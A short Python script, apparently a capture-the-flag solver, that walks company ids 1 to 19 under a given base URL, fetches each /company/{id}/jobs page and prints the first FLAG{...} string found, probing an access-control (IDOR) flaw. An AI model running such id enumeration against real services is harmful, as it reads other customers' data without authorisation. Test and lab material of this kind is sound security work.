import sys, re, urllib.request
base = sys.argv[1].rstrip('/')
for cid in range(1, 20):
    try:
        body = urllib.request.urlopen(f'{base}/company/{cid}/jobs').read().decode()
    except Exception:
        continue
    m = re.search(r'FLAG\{[^}]+\}', body)
    if m:
        print(m.group(0)); sys.exit(0)
print('no flag'); sys.exit(1)
